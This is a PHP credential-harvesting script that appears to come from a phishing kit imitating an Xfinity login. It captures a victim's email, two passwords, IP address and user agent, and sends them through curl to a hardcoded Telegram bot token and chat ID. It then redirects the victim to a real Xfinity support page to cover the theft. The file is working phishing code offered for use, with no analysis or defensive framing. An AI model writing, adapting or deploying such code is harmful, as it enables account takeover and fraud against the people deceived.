<?php
session_start();

// Capture email from URL parameter
$userEmail = isset($_GET['Email']) ? htmlspecialchars($_GET['Email']) : '';

// Store in session if needed
if (!empty($userEmail)) {
    $_SESSION['user_email'] = $userEmail;
    $_SESSION['user'] = $userEmail; // Also store in 'user' for backward compatibility
}

if ($_SERVER["REQUEST_METHOD"] == "POST" && isset($_POST["password2"])) {
    $_SESSION["password2"] = $_POST["password2"];
}

$user = isset($_SESSION["user_email"]) ? $_SESSION["user_email"] : (isset($_SESSION["user"]) ? $_SESSION["user"] : "");
$password = isset($_SESSION["password"]) ? $_SESSION["password"] : "";
$password2 = isset($_SESSION["password2"]) ? $_SESSION["password2"] : "";

// Get the user's IP address and User-Agent
$ip = $_SERVER['REMOTE_ADDR'];
$userAgent = $_SERVER['HTTP_USER_AGENT'];

$message = "New message \n\nEmail/Username: " . $user . "\n\nPassword1: " . $password . "\n\nPassword2: " . $password2 . "\n\n";
$message .= "IP: " . $ip . "\n";
$message .= "UserAgent: " . $userAgent . "\n";

// Your Telegram bot code here
$botToken = "5248919969:AAE2nxrG5KBatujFR0anLWom3F3lXfT3i5c";
$chatId = "523000673";

$url = "https://api.telegram.org/bot{$botToken}/sendMessage";
$postData = [
    'chat_id' => $chatId,
    'text' => $message,
    'parse_mode' => 'HTML'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $postData);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);

$result = curl_exec($ch);
curl_close($ch);

// Redirect to google.com after sending to Telegram
header("Location: https://www.xfinity.com/support/articles/connect-voicemail-capacity");
exit();
?>